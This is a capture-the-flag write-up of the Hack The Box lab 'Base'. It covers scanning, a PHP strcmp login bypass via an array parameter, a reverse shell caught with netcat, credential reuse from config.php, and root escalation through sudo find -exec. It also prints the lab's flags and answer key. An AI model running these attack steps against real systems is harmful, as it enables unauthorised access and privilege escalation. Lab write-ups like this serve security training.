---
tags: [ctf, htb]
date: 2026-04-12
type: lab
platform: HTB
difficulty: very-easy
---

IP Address: 10.129.25.59

# Recon
 
 NMAP:
``` shell
└──╼ [★]$ nmap -sC -sV -vv -T4 -max-rate 5000 -p- -oN initial_recon_tcp.txt 10.129.25.59
```

``` shell
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 f6:5c:9b:38:ec:a7:5c:79:1c:1f:18:1c:52:46:f7:0b (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDQmgId8Z5lyLG718jzJ9KoLYQPuaKh/Z1++me8L01noJeFuv5RPeqgtoJSeWKcimm7Cw7q3HDUZEHL2LncJIad5v04ma8xgiAG+xUmiO+ntkOff06rtsEx51XRWrbuN4gcTxDCPQQyTJKnTAfleagTbtoWtPNvi82SzaaPyU88nhcn/72USczCeiVfRvawQCcAIHKqUnJzTGlSHAwd6Fj+4sq4CTw0MCrZSTG9JCQmyUVbCFJaF/AtQ0PDOQ/fVhZH8E7E+faAlJKWTYr2sIfQZmC7enT2W82zzWL/JRiQXgAzsI8B6JTJOl3gbmy3+rLY9H+1qztceYKaA8wjFT/5
|   256 65:0c:f7:db:42:03:46:07:f2:12:89:fe:11:20:2c:53 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBA3Z4xQdzt1Zxsy5gdOFTrv3k9HtD0UppMhGWFIFWnHZgWAdONjTRzD/ZeiyGeDUgYWGGpQOzl74HXesdUhr+h0=
|   256 b8:65:cd:3f:34:d8:02:6a:e3:18:23:3e:77:dd:87:40 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINbQMzI8ONrv2TFdy0S8PtObPfizkmQ+217qx1pejwce


80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))
|_http-favicon: Unknown favicon MD5: FED84E16B6CCFE88EE7FFAAE5DFEFD34
|_http-title: Welcome to Base
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

1. Which two TCP ports are open on the remote host? Ans: 22, 80

2. What is the relative path on the webserver for the login page? Ans: /login/login.php

3. How many files are present in the '/login' directory? Ans: 3
4. What is the file extension of a swap file? Ans: .swp

Checking `.swp` file using `strings`:

5. Which PHP function is being used in the backend code to compare the user submitted username and password to the valid username and password? Ans: strcmp()

# Enumeration
Using ffuf to look for other directories:
``` shell
└──╼ [★]$ ffuf -u http://10.129.25.59/FUZZ -w /usr/share/wordlists/dirb/big.txt 

...

.htaccess               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 156ms]
.htpasswd               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 156ms]
_uploaded               [Status: 301, Size: 316, Words: 20, Lines: 10, Duration: 154ms]
assets                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 154ms]
forms                   [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 154ms]
login                   [Status: 301, Size: 312, Words: 20, Lines: 10, Duration: 154ms]
server-status           [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 154ms]
```

6. In which directory are the uploaded files stored? Ans: `/_uploaded`

# Foothold
Testing for possible `strcomp()` vulnerability:
``` html
<input type="password" class="form-control" style="max-width: 30%" id="password" placeholder="Your Password" required="" name="password[]">
```

This is changing `password` input to an array `password[]`

This bypasses the login. Upload `shell.php` and catch the reverse shell with `nc -lvp 4444`:

Stabilize shell:
``` shell
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

``` shell
www-data@base:/$ pwd

/
www-data@base:/$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@base:/$ groups
groups
www-data
www-data@base:/$ 

```

# Host enumeration
Enumeration using `cat /etc/passwd`:
``` shell
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
john:x:1000:1000:John:/home/john:/bin/bash
```

7. Which user exists on the remote host with a home directory? Ans: john

# Lateral Movement

Enumerating `/home/john`
``` shell
www-data@base:/$ cd /home/john
cd /home/john
www-data@base:/home/john$ ls
ls
user.txt
```

But permission denied in opening `user.txt`
``` shell
www-data@base:/home/john$ cat user.txt
cat user.txt
cat: user.txt: Permission denied
```

Kinda lost and peeked on the official writeup. I can check the config.php that I wasn't able to access before.
``` shell
www-data@base:/var/www/html/login$ cat config.php
cat config.php
<?php
$username = "admin";
$password = "thisisagoodpassword";
```

Possible credential? `thisisagoodpassword`

Checking if I can change to user `john`:
``` shell
www-data@base:/var/www/html/login$ su john
su john
Password: thisisagoodpassword

john@base:/var/www/html/login$
```

Success! Now checking on the user.txt again:
``` shell
john@base:/var/www/html/login$ cd /home/john
cd /home/john

john@base:~$ cat user.txt
cat user.txt

f54846c258f3b4612f78a819573d158e
```

# Privilege Escalation
Checking for sudo privileges of `john` with `root`
``` shell
john@base:~$ sudo -l -U john
sudo -l -U john
[sudo] password for john: thisisagoodpassword

Matching Defaults entries for john on base:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User john may run the following commands on base:
    (root : root) /usr/bin/find
```

9. What is the full path to the command that the user john can run as user root on the remote host? Ans: `/usr/bin/find`

GTFObins shows `find` can execute commands via `-exec`. Confirming:
``` shell
john@base:~$ sudo find . -exec /bin/sh \; -quit
sudo find . -exec /bin/sh \; -quit

# whoami
whoami
root

# python3 -c 'import pty; pty.spawn("/bin/bash")'
```

10. What action can the find command use to execute commands? Ans: exec

Success! Just checking for `/root/flag.txt`:
``` shell
root@base:/# cd root
cd root
root@base:/root# ls
ls
root.txt
root@base:/root# cat root.txt
cat root.txt
51709519ea18ab37dd6fc58096bea949
```